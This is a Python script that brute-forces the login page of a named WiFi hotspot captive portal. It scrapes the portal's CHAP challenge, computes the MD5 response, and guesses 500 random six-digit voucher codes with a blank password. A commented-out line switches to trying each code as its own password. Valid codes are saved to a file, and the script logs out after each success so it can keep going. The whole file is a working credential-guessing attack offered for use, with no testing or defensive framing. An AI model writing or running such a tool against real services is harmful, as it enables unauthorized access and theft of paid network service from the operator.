import re
import hashlib
import requests
import os
import secrets
from bs4 import BeautifulSoup

TARGET_DOMAIN = "http://www.kyawcopier.hotspot.com"
TARGET_URL = f"{TARGET_DOMAIN}/login"
LOGOUT_URL = f"{TARGET_DOMAIN}/logout"
MAX_ATTEMPT = 500



def check_credentials(session, username, password):
    """
    Handles a single challenge-response cycle for a given username and password.
    Returns True if login succeeds, False otherwise.
    """
    # 1. Clear previous session cookies to get a fresh CHAP challenge
    session.cookies.clear()

    # 2. Fetch the login page for the fresh challenge
    response = session.get(TARGET_URL)
    html_content = response.text

    match = re.search(r"hexMD5\('([^']+)'\s*\+\s*document\.login\.password\.value\s*\+\s*'([^']+)'\)", html_content)
    if not match:
        raise ValueError("Could not parse CHAP ID or challenge string from page.")

    chap_id_str = match.group(1)
    challenge_str = match.group(2)

    # 3. Convert octal escape sequences into raw bytes
    chap_id_bytes = chap_id_str.encode('latin1').decode('unicode-escape').encode('latin1')
    challenge_bytes = challenge_str.encode('latin1').decode('unicode-escape').encode('latin1')

    # 4. Compute MD5 Hash
    payload_bytes = chap_id_bytes + password.encode('utf-8') + challenge_bytes
    hashed_password = hashlib.md5(payload_bytes).hexdigest()

    # 5. Submit POST request
    post_data = {
        'username': username,
        'password': hashed_password,
        'dst': '',
        'popup': 'true'
    }
    
    post_response = session.post(TARGET_URL, data=post_data)

    # 6. Parse response
    soup = BeautifulSoup(post_response.text, 'html.parser')
    error_div = soup.find('div', class_='error')

    if error_div and error_div.text.strip():
        return False
    return True
    
def force_logout(url=LOGOUT_URL):
    params = {"erase-cookie": "True"}
    response = requests.get(url, params)
    
    if response.status_code == 200:
        print("[+] Logout Successfully!")
    else:
        print(f"[!] Logout Failed, Status Code :{response.status_code}")
        
if __name__ == "__main__":
 
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"
    })

    results = {"valid": [], "invalid": []}
    
    for _ in range(MAX_ATTEMPT):
        username = f"{secrets.randbelow(1000000):06d}"
        #username = "463628"
        # password is blank for kyaw copier only
        password = ""
        
        # password is the same as username
        #password = username
        
        try:
            is_valid = check_credentials(session, username, password)
            if is_valid:
                print(f"[+] VALID: {username}")
                results["valid"].append(username)
                force_logout()
            else:
                print(f"[-] INVALID: {username}")
                results["invalid"].append(username)
        except Exception as e:
            print(f"[!] ERROR testing {username}: {e}")

    # Save valid codes to a separate output file
    with open("valid_codes.txt", "w", encoding="utf-8") as f:
        for code in results["valid"]:
            f.write(f"{code}\n")

    print("\n--- Summary ---")
    print(f"Valid: {len(results['valid'])} (saved to valid_codes.txt)")
    print(f"Invalid: {len(results['invalid'])}")





